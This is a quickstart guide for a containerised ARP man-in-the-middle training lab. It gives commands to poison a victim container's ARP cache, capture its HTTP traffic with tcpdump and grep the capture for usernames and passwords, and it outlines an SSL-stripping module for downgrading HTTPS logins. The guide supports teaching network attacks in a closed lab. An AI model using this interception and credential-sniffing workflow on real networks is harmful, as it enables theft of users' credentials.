# ARP MITM Lab — Quickstart (single attacker terminal, GUI victim)

Open **one** terminal, become the attacker, run everything from there. The
victim is the GUI Firefox — you drive it by hand, no victim-side commands.

---

## 1. Start the lab (with GUI) + enter the attacker

From the repo root on your Mac:

```bash
docker compose --profile gui up -d && docker compose exec tool-node bash
```

Your prompt becomes `root@...:/app#` — you are now inside the attacker
(`tool-node`, `10.10.0.66`). **Every command below runs from this one shell.**

The victim's browser is at <http://127.0.0.1:3000> (open in your own browser).

> If the prompt shows `:~#` instead of `:/app#`, run once:
> `export PATH=/opt/venv/bin:$PATH PYTHONPATH=/app/src`

---

## 2. Launch the attack (backgrounded — do NOT press Ctrl+C)

Poison the GUI browser victim (`.12`). The trailing `&` backgrounds it; after it
prints `Running modules…`, just press **Enter** to get your prompt back —
pressing Ctrl+C here would kill the attack you just started.

```bash
python -m nettool --modules arp --targets 10.10.0.12 --gateway 10.10.0.254 &
```

Confirm exactly one is running:

```bash
ps aux | grep "[n]ettool"
```

---

## 3. Sniff → browse → search

The order is everything: **start the capture, then browse, then stop.** A
sniffer only records traffic that happens while it is running.

Start recording to a file:

```bash
tcpdump -i eth0 -s0 -w /captures/live.pcap 'host 10.10.0.12 and tcp port 80'
```

Leave it running. Switch to Firefox at <http://127.0.0.1:3000>, go to
**http://bank.lab**, and log in (`alice` / `LabPassword123`). Reload once or
twice. Then come back and press **Ctrl+C** to stop the capture.

Check it recorded something:

```bash
tcpdump -r /captures/live.pcap 2>/dev/null | wc -l
```

`0` means nothing was browsing during the capture — redo with Firefox active.

### Search the sniffed packets

Pull the interesting lines out of the capture:

```bash
tcpdump -r /captures/live.pcap -n -A 2>/dev/null | grep -iE 'password|username|POST |GET |Host:'
```

- To hunt specifically for credentials:

```bash
tcpdump -r /captures/live.pcap -n -A 2>/dev/null | grep -iE 'password|username'
```

- To see every HTTP request the victim made:

```bash
tcpdump -r /captures/live.pcap -n -A 2>/dev/null | grep -iE 'GET |POST |Host:'
```

The file is also on your Mac at `captures/live.pcap` — open it in Wireshark and
*Follow HTTP Stream* for the full request/response.

---

## 4. What you will and won't find

- **You WILL see** the browser's requests flowing through you — proof of the
  MITM (each packet appears twice: inbound, then your forwarded copy).
- **You will NOT find the password** in the grep. The server answers
  `302 -> https://`, the browser upgrades to encrypted HTTPS on port 443, and
  the login never crosses port 80 in cleartext. The search will show the
  `GET /` and the redirect, but no `password=...`.

To make the GUI login readable you need the `http_proxy` SSL-stripping module
(`src/nettool/modules/http_proxy.py`, still a stub): it rewrites the
`302 -> https://` back to `http://` so the browser stays in cleartext with you.
Once built, the same search returns `username=alice&password=LabPassword123`.

---

## 5. Stop / clean up

```bash
pkill -f nettool
```

```bash
exit
```

```bash
docker compose down
```

---

## Notes

- **Background the attack with `&` and press Enter, not Ctrl+C.** Ctrl+C after
  backgrounding kills it — the most common mistake here.
- **Sniffer first, browse second, Ctrl+C last.** `0 packets captured` always
  means the victim was idle during the capture, never that sniffing failed.
- **Keep one attacker.** `pkill -f nettool` clears any you've stacked.
- **GUI victim = HTTPS.** The browser upgrades to HTTPS, so credential capture
  from it depends on the `http_proxy` module.
